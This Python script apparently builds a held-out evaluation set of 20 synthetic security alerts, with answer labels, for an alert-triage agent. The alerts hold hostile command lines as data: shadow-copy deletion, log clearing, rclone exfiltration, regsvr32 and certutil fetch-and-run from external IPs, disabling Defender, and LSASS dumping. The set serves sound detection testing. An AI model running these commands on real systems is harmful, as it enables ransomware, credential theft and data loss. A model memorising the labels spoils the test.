"""Second held-out evaluation set (20 alerts) for policy v1 vs v3 on unseen alerts.

Built on 2026-12-03, after policy v3 became the default and after the authorized-activity
amendment. Nothing in the pipeline was changed while or after these were written. Labels
follow the written policy (triage_agents/severity_policy.py) and were committed before any
model ran on these alerts.

Coverage, so the set tests each part of the policy:
- critical (4): recovery inhibition, log clearing, exfiltration, C2 beacon plus discovery.
- high (7): each "strong behavior" in the policy, two of them also matching a past
  confirmed incident (that should raise confidence, not severity).
- medium (3) and low (3): suspicious-but-weak activity, and two authorized activities
  (the amended rule: low, verify the authorization).
- informational (3): a past false positive and two signed Windows binaries whose imports
  look alarming.

Usage:  uv run python eval/heldout2/make_alerts.py
"""

from __future__ import annotations

import json
import random
import sys
from pathlib import Path

HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE.parent))

from make_alerts import SYS32, conn, dns, explorer, fake_hash, proc, timer  # noqa: E402

from triage_agents.schemas import AlertBundle  # noqa: E402

OUT = HERE / "alerts"
PS = SYS32 + r"\WindowsPowerShell\v1.0\powershell.exe"
CMD = SYS32 + r"\cmd.exe"


# ---------------------------------------------------------------- critical

def h01():
    u = "CORP\\svc-sql"
    return {
        "alert_id": "HOLD2-01", "title": "Backup catalog and snapshot commands on a file server", "source": "EDR",
        "host": "SRV-FS-03", "description": "Several recovery-related commands ran from one command shell.",
        "process_events": [
            proc(0, 900, 700, SYS32 + r"\services.exe", "services.exe", "NT AUTHORITY\\SYSTEM"),
            proc(40, 5200, 900, CMD, r"cmd.exe /c C:\Windows\Temp\c.bat", u),
            proc(42, 5210, 5200, SYS32 + r"\wbem\WMIC.exe", "wmic shadowcopy delete /nointeractive", u),
            proc(45, 5220, 5200, SYS32 + r"\wbadmin.exe", "wbadmin delete catalog -quiet", u),
            proc(47, 5230, 5200, SYS32 + r"\bcdedit.exe", "bcdedit /set {default} recoveryenabled No", u),
        ],
    }


def h02():
    u = "CORP\\svc-deploy"
    return {
        "alert_id": "HOLD2-02", "title": "Event log maintenance commands on an application server", "source": "SIEM",
        "host": "SRV-APP-04", "description": "Log commands run interactively at 03:10 local time.",
        "process_events": [
            explorer(u),
            proc(30, 6100, 2000, PS, 'powershell.exe -Command "Clear-EventLog -LogName Security, System"', u),
            proc(55, 6120, 2000, CMD, "cmd.exe", u),
            proc(58, 6130, 6120, SYS32 + r"\wevtutil.exe", "wevtutil cl Microsoft-Windows-PowerShell/Operational", u),
        ],
    }


def h03():
    u = "CORP\\dlee"
    tool = r"C:\Users\dlee\AppData\Local\Temp\rc\rclone.exe"
    return {
        "alert_id": "HOLD2-03", "title": "High outbound volume from a workstation", "source": "NDR",
        "host": "WS-LEG-14", "description": "Outbound transfer well above this host's baseline.",
        "process_events": [
            explorer(u),
            proc(10, 7300, 2000, PS, "powershell.exe", u),
            proc(25, 7310, 7300, tool,
                 tool + r" copy C:\Users\dlee\Documents\Contracts store:archive-77 --transfers 8", u),
        ],
        "network_connections": [
            conn(27, 7310, "198.51.100.210", 443, 48_500_000, 210_000, "upload.cloudstore-files.example", src="10.20.4.14"),
            conn(29, 7310, "198.51.100.211", 443, 31_200_000, 150_000, "upload.cloudstore-files.example", src="10.20.4.14"),
        ],
        "dns_queries": [dns(26, "upload.cloudstore-files.example", ["198.51.100.210", "198.51.100.211"])],
    }


def h04():
    rng = random.Random(404_404)
    u = "CORP\\tnguyen"
    implant = r"C:\ProgramData\IntelGfx\igfxsvc.exe"
    return {
        "alert_id": "HOLD2-04", "title": "Unknown service process with steady outbound traffic", "source": "EDR",
        "host": "WS-ENG-22", "description": "Process outside Program Files talking to one external host; shell activity followed.",
        "process_events": [
            explorer(u),
            proc(5, 3300, 2000, implant, implant, u),
            proc(900, 3310, 3300, CMD, "cmd.exe /c whoami /all", u),
            proc(930, 3320, 3300, CMD, 'cmd.exe /c net group "domain admins" /domain', u),
            proc(965, 3330, 3300, CMD, "cmd.exe /c nltest /dclist:corp", u),
            proc(1010, 3340, 3300, CMD, "cmd.exe /c systeminfo", u),
        ],
        "network_connections": [conn(t, 3300, "198.51.100.91", 8443, rng.randint(400, 700), rng.randint(900, 1500),
                                     "telemetry.gfx-update.example", src="10.20.3.22")
                                for t in timer(rng, 10, 12, 120, 6)],
        "dns_queries": [dns(8, "telemetry.gfx-update.example", ["198.51.100.91"])],
    }


# ---------------------------------------------------------------- high

def h05():
    u = "CORP\\rsingh"
    return {
        "alert_id": "HOLD2-05", "title": "Script file from Downloads launched a system utility", "source": "EDR",
        "host": "WS-MKT-19", "description": "A .js file was opened, then regsvr32 ran.",
        "process_events": [
            explorer(u),
            proc(12, 4500, 2000, SYS32 + r"\wscript.exe", r'wscript.exe "C:\Users\rsingh\Downloads\shipping_label.js"', u),
            proc(14, 4510, 4500, SYS32 + r"\regsvr32.exe",
                 "regsvr32.exe /s /n /u /i:https://198.51.100.77/r.sct scrobj.dll", u),
        ],
        "network_connections": [conn(15, 4510, "198.51.100.77", 443, 700, 9_000)],
    }


def h06():
    return {
        "alert_id": "HOLD2-06", "title": "New unsigned executable in a temp folder", "source": "EDR",
        "host": "WS-SUP-03", "description": "Static scan of C:\\Users\\mbrown\\AppData\\Local\\Temp\\svc_helper.exe.",
        "file": {"file_name": "svc_helper.exe", "sha256": fake_hash("hold2-06"), "size_bytes": 64_512,
                 "file_type": "PE32+ executable (console)", "signed": False,
                 "imports": {"KERNEL32.dll": ["OpenProcess", "VirtualAllocEx", "WriteProcessMemory",
                                              "CreateRemoteThread", "CreateToolhelp32Snapshot", "Process32NextW",
                                              "CloseHandle"]},
                 "sections": [{"name": ".text", "virtual_size": 36_864, "raw_size": 36_864, "entropy": 6.1},
                              {"name": ".rdata", "virtual_size": 12_288, "raw_size": 12_288, "entropy": 4.9},
                              {"name": ".data", "virtual_size": 4_096, "raw_size": 2_048, "entropy": 2.2}],
                 "strings": ["explorer.exe", "target not found", "ok"]},
    }


def h07():
    u = "CORP\\jlopez"
    return {
        "alert_id": "HOLD2-07", "title": "Endpoint protection settings changed from PowerShell", "source": "EDR",
        "host": "WS-FIN-44", "description": "Security product configuration changed outside the management console.",
        "process_events": [
            explorer(u),
            proc(20, 5600, 2000, PS,
                 r'powershell.exe -Command "Set-MpPreference -DisableRealtimeMonitoring $true; '
                 r'Add-MpPreference -ExclusionPath C:\ProgramData\svc"', u),
        ],
    }


def h08():
    u = "CORP\\kwilson"
    fake = r"C:\ProgramData\Microsoft\Crypto\lsass.exe"
    return {
        "alert_id": "HOLD2-08", "title": "Process with a system name started from a shell", "source": "EDR",
        "host": "WS-HR-12", "description": "A process named like a Windows component was started by cmd.exe.",
        "process_events": [
            explorer(u),
            proc(15, 4100, 2000, CMD, "cmd.exe", u),
            proc(22, 4110, 4100, fake, fake + " -k", u),
        ],
    }


def h09():
    u = "CORP\\eclark"
    payload = r"C:\Users\eclark\AppData\Local\Temp\inv.exe"
    office = r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE"
    return {
        "alert_id": "HOLD2-09", "title": "Word started a command shell", "source": "EDR",
        "host": "WS-ACC-31", "description": "A document opened from email was followed by shell activity.",
        "process_events": [
            explorer(u),
            proc(5, 3900, 2000, office, r'WINWORD.EXE /n "C:\Users\eclark\Downloads\remittance_1127.docm"', u),
            proc(31, 3910, 3900, CMD,
                 rf"cmd.exe /c certutil -urlcache -split -f http://203.0.113.50/inv.exe {payload} & {payload}", u),
            proc(33, 3920, 3910, SYS32 + r"\certutil.exe",
                 rf"certutil -urlcache -split -f http://203.0.113.50/inv.exe {payload}", u),
            proc(38, 3930, 3910, payload, payload, u),
        ],
        "network_connections": [conn(34, 3920, "203.0.113.50", 80, 400, 245_000)],
    }


def h10():
    rng = random.Random(1_010_010)
    alphabet = "abcdefghijklmnopqrstuvwxyz234567"
    queries = ["".join(rng.choice(alphabet) for _ in range(52)) + f".s{i}.t.dnsmetrics.example" for i in range(14)]
    u = "CORP\\opatel"
    tool = r"C:\Users\Public\dnshelper.exe"
    return {
        "alert_id": "HOLD2-10", "title": "Unusually long DNS queries to one domain", "source": "DNS sensor",
        "host": "WS-ENG-35", "description": "Many long subdomain lookups under the same parent domain.",
        "process_events": [explorer(u), proc(4, 6600, 2000, tool, tool, u)],
        "dns_queries": [dns(6 + 2 * i, q, ["198.51.100.130"]) for i, q in enumerate(queries)],
    }


def h11():
    rng = random.Random(1_111_111)
    u = "CORP\\kpatel"
    exe = r"C:\Users\kpatel\AppData\Roaming\Microsoft\OneDriveUpd.exe"
    return {
        "alert_id": "HOLD2-11", "title": "Periodic HTTPS from a per-user updater", "source": "NDR",
        "host": "WS-SAL-16", "description": "Regular outbound connections from a process in the user profile.",
        "process_events": [explorer(u), proc(3, 5800, 2000, exe, exe + " /background", u)],
        "network_connections": [conn(t, 5800, "198.51.100.23", 443, rng.randint(300, 520), rng.randint(700, 1100),
                                     "static-cdn.badupdate.example", src="10.20.2.16")
                                for t in timer(rng, 30, 10, 300, 12)],
        "dns_queries": [dns(28, "static-cdn.badupdate.example", ["198.51.100.23"])],
    }


# ---------------------------------------------------------------- medium

def h12():
    return {
        "alert_id": "HOLD2-12", "title": "Downloaded executable with compressed sections", "source": "EDR",
        "host": "WS-OPS-27", "description": "Static scan of C:\\Users\\lgarcia\\Downloads\\invoice_viewer.exe.",
        "file": {"file_name": "invoice_viewer.exe", "sha256": fake_hash("hold2-12"), "size_bytes": 412_160,
                 "file_type": "PE32 executable (GUI)", "signed": False,
                 "imports": {"KERNEL32.dll": ["LoadLibraryA", "GetProcAddress", "VirtualProtect", "ExitProcess"]},
                 "sections": [{"name": "UPX0", "virtual_size": 983_040, "raw_size": 0, "entropy": 0.0},
                              {"name": "UPX1", "virtual_size": 401_408, "raw_size": 401_408, "entropy": 7.92},
                              {"name": ".rsrc", "virtual_size": 8_192, "raw_size": 8_192, "entropy": 3.6}],
                 "strings": ["UPX!", "Invoice Viewer 2.1"]},
    }


def h13():
    u = "CORP\\afoster"
    return {
        "alert_id": "HOLD2-13", "title": "Several system information commands from one shell", "source": "EDR",
        "host": "WS-FIN-52", "description": "Built-in commands run in quick succession by a finance user.",
        "process_events": [
            explorer(u),
            proc(60, 7700, 2000, CMD, "cmd.exe", u),
            proc(75, 7710, 7700, SYS32 + r"\whoami.exe", "whoami /all", u),
            proc(92, 7720, 7700, SYS32 + r"\ipconfig.exe", "ipconfig /all", u),
            proc(110, 7730, 7700, SYS32 + r"\net.exe", "net localgroup administrators", u),
            proc(131, 7740, 7700, SYS32 + r"\systeminfo.exe", "systeminfo", u),
        ],
    }


def h14():
    rng = random.Random(1_414_141)
    u = "CORP\\bturner"
    exe = r"C:\Users\bturner\AppData\Local\Programs\notesync\notesync.exe"
    times, t = [], 40.0
    for _ in range(9):
        times.append(t)
        t += rng.uniform(70, 560)
    return {
        "alert_id": "HOLD2-14", "title": "Recurring connections to an external host on a non-web port", "source": "NDR",
        "host": "WS-DES-08", "description": "A user-installed application connects out repeatedly.",
        "process_events": [explorer(u), proc(20, 6900, 2000, exe, exe, u)],
        "network_connections": [conn(x, 6900, "198.51.100.140", 8088, rng.randint(300, 4_000), rng.randint(500, 9_000),
                                     src="10.20.6.8") for x in times],
    }


# ---------------------------------------------------------------- low

def h15():
    return {
        "alert_id": "HOLD2-15", "title": "Unsigned executable written by a user", "source": "EDR",
        "host": "WS-OPS-33", "description": "Static scan of C:\\Users\\cyoung\\Desktop\\netcheck.exe.",
        "file": {"file_name": "netcheck.exe", "sha256": fake_hash("hold2-15"), "size_bytes": 48_640,
                 "file_type": "PE32+ executable (console)", "signed": False,
                 "imports": {"KERNEL32.dll": ["LoadLibraryW", "GetProcAddress", "Sleep", "ExitProcess"],
                             "WS2_32.dll": ["WSAStartup", "connect", "send", "recv"]},
                 "sections": [{"name": ".text", "virtual_size": 28_672, "raw_size": 28_672, "entropy": 6.0},
                              {"name": ".rdata", "virtual_size": 8_192, "raw_size": 8_192, "entropy": 4.5}],
                 "strings": ["http://192.0.2.61/status", r"C:\ProgramData\netcheck\log.txt", "latency ms"]},
    }


def h16():
    u = "CORP\\lab-admin"
    tool = r"C:\Tools\Sysinternals\procdump64.exe"
    return {
        "alert_id": "HOLD2-16", "title": "Memory dump of a protected process", "source": "EDR",
        "host": "LAB-01", "description": "A dump of lsass.exe was written to disk.",
        "process_events": [
            explorer(u),
            proc(8, 3500, 2000, CMD, "cmd.exe", u),
            proc(20, 3510, 3500, tool, tool + r" -accepteula -ma lsass.exe C:\Lab\dumps\lsass.dmp", u),
        ],
    }


def h17():
    rng = random.Random(1_717_171)
    u = "CORP\\redteam-op1"
    exe = r"C:\Users\redteam-op1\AppData\Local\Temp\agent.exe"
    return {
        "alert_id": "HOLD2-17", "title": "Periodic HTTPS from a binary in a temp folder", "source": "EDR",
        "host": "WS-RT-01", "description": "Regular outbound connections from a process started in Temp.",
        "process_events": [explorer(u), proc(6, 4700, 2000, exe, exe, u)],
        "network_connections": [conn(t, 4700, "198.51.100.240", 443, rng.randint(300, 600), rng.randint(600, 1_200),
                                     "redteam-c2.example", src="10.20.9.31")
                                for t in timer(rng, 15, 10, 60, 3)],
        "dns_queries": [dns(14, "redteam-c2.example", ["198.51.100.240"])],
    }


# ---------------------------------------------------------------- informational

def h18():
    return {
        "alert_id": "HOLD2-18", "title": "Burst of failed DNS lookups", "source": "DNS sensor",
        "host": "PRN-03", "description": "The same name failed to resolve many times in a few minutes.",
        "dns_queries": [dns(10 + 20 * i, "old-print-server.corp.example") for i in range(9)],
    }


def h19():
    return {
        "alert_id": "HOLD2-19", "title": "System installer binary with download and execute imports", "source": "EDR",
        "host": "WS-IT-09", "description": "Static scan of C:\\Windows\\System32\\msiexec.exe after an integrity alert.",
        "file": {"file_name": "msiexec.exe", "sha256": fake_hash("hold2-19"), "size_bytes": 69_632,
                 "file_type": "PE32+ executable (GUI)", "signed": True,
                 "imports": {"urlmon.dll": ["URLDownloadToFileW"], "KERNEL32.dll": ["WinExec", "CreateProcessW"],
                             "msi.dll": ["MsiInstallProductW"]},
                 "sections": [{"name": ".text", "virtual_size": 40_960, "raw_size": 40_960, "entropy": 6.2},
                              {"name": ".rdata", "virtual_size": 12_288, "raw_size": 12_288, "entropy": 4.8},
                              {"name": ".rsrc", "virtual_size": 8_192, "raw_size": 8_192, "entropy": 3.4}],
                 "strings": ["Windows Installer", "Microsoft Corporation"]},
    }


def h20():
    return {
        "alert_id": "HOLD2-20", "title": "Process-reading imports in a system utility", "source": "EDR",
        "host": "WS-HR-18", "description": "Static scan of C:\\Windows\\System32\\Taskmgr.exe.",
        "file": {"file_name": "Taskmgr.exe", "sha256": fake_hash("hold2-20"), "size_bytes": 1_302_528,
                 "file_type": "PE32+ executable (GUI)", "signed": True,
                 "imports": {"KERNEL32.dll": ["OpenProcess", "ReadProcessMemory", "TerminateProcess",
                                              "CreateToolhelp32Snapshot", "Process32NextW"],
                             "ADVAPI32.dll": ["OpenProcessToken", "AdjustTokenPrivileges"]},
                 "sections": [{"name": ".text", "virtual_size": 798_720, "raw_size": 798_720, "entropy": 6.3},
                              {"name": ".rdata", "virtual_size": 327_680, "raw_size": 327_680, "entropy": 5.2},
                              {"name": ".rsrc", "virtual_size": 155_648, "raw_size": 155_648, "entropy": 4.1}],
                 "strings": ["Task Manager", "Microsoft Corporation"]},
    }


LABELS = {
    "HOLD2-01": {"severity": "critical", "techniques": ["T1490"],
                 "why": "Shadow copies and the backup catalog deleted, recovery disabled: ransomware precursor."},
    "HOLD2-02": {"severity": "critical", "techniques": ["T1685.005"],
                 "why": "Security, System and PowerShell logs cleared interactively at night: covering tracks."},
    "HOLD2-03": {"severity": "critical", "techniques": ["T1567.002"],
                 "why": "rclone from Temp copying a contracts folder to cloud storage, ~80 MB out: exfiltration."},
    "HOLD2-04": {"severity": "critical", "techniques": ["T1071.001", "T1033", "T1087.002", "T1482", "T1082"],
                 "why": "Steady beacon from a fake Intel service, then discovery commands from it: hands-on attacker."},
    "HOLD2-05": {"severity": "high", "techniques": ["T1218.010", "T1059.007"],
                 "why": "JS from Downloads ran regsvr32 with a remote scriptlet (Squiblydoo); no impact yet."},
    "HOLD2-06": {"severity": "high", "techniques": ["T1055"],
                 "why": "Unsigned Temp binary built for remote thread injection into explorer.exe."},
    "HOLD2-07": {"severity": "high", "techniques": ["T1685"],
                 "why": "Real-time protection disabled and an exclusion added outside management."},
    "HOLD2-08": {"severity": "high", "techniques": ["T1036.005"],
                 "why": "lsass.exe running from ProgramData: masquerading as a system binary."},
    "HOLD2-09": {"severity": "high", "techniques": ["T1204.002", "T1105"],
                 "why": "Macro document ran certutil to download and run a payload; IP matches a past incident "
                        "(raises confidence, not severity)."},
    "HOLD2-10": {"severity": "high", "techniques": ["T1071.004"],
                 "why": "52-character encoded subdomains under one domain: DNS tunneling."},
    "HOLD2-11": {"severity": "high", "techniques": ["T1071.001"],
                 "why": "Beacon to an IP from a past confirmed incident; no discovery or impact yet."},
    "HOLD2-12": {"severity": "medium", "techniques": ["T1027.002"],
                 "why": "UPX-packed unsigned download; packing alone, no behavior observed."},
    "HOLD2-13": {"severity": "medium", "techniques": ["T1033", "T1016", "T1069.001", "T1082"],
                 "why": "Discovery commands by a finance user with no IT role; discovery alone."},
    "HOLD2-14": {"severity": "medium", "techniques": ["T1571"],
                 "why": "Irregular recurring connections on a non-standard port; possible C2, not confirmed."},
    "HOLD2-15": {"severity": "low", "techniques": [],
                 "why": "Unsigned network utility with dynamic API resolution and an IP string; weak signals only."},
    "HOLD2-16": {"severity": "low", "techniques": ["T1003.001"],
                 "why": "procdump of LSASS on the lab host where the same activity was authorized before; "
                        "low, confirm the authorization."},
    "HOLD2-17": {"severity": "low", "techniques": ["T1071.001"],
                 "why": "Red-team operator on the red-team host beaconing to the authorized red-team domain; "
                        "low, confirm the exercise is active."},
    "HOLD2-18": {"severity": "informational", "techniques": [],
                 "why": "Printer retrying a decommissioned print server; the same alert was closed as a false positive."},
    "HOLD2-19": {"severity": "informational", "techniques": [],
                 "why": "Signed Windows Installer in System32; downloading and running packages is its job."},
    "HOLD2-20": {"severity": "informational", "techniques": [],
                 "why": "Signed Task Manager in System32; reading and ending processes is its job."},
}

BUILDERS = [h01, h02, h03, h04, h05, h06, h07, h08, h09, h10,
            h11, h12, h13, h14, h15, h16, h17, h18, h19, h20]


def main() -> None:
    OUT.mkdir(parents=True, exist_ok=True)
    for build in BUILDERS:
        alert = build()
        AlertBundle.model_validate(alert)
        (OUT / f"{alert['alert_id']}.json").write_text(json.dumps(alert, indent=1) + "\n", encoding="utf-8", newline="\n")
    (HERE / "labels.json").write_text(json.dumps(LABELS, indent=1) + "\n", encoding="utf-8", newline="\n")
    print(f"wrote {len(BUILDERS)} alerts and eval/heldout2/labels.json")


if __name__ == "__main__":
    main()
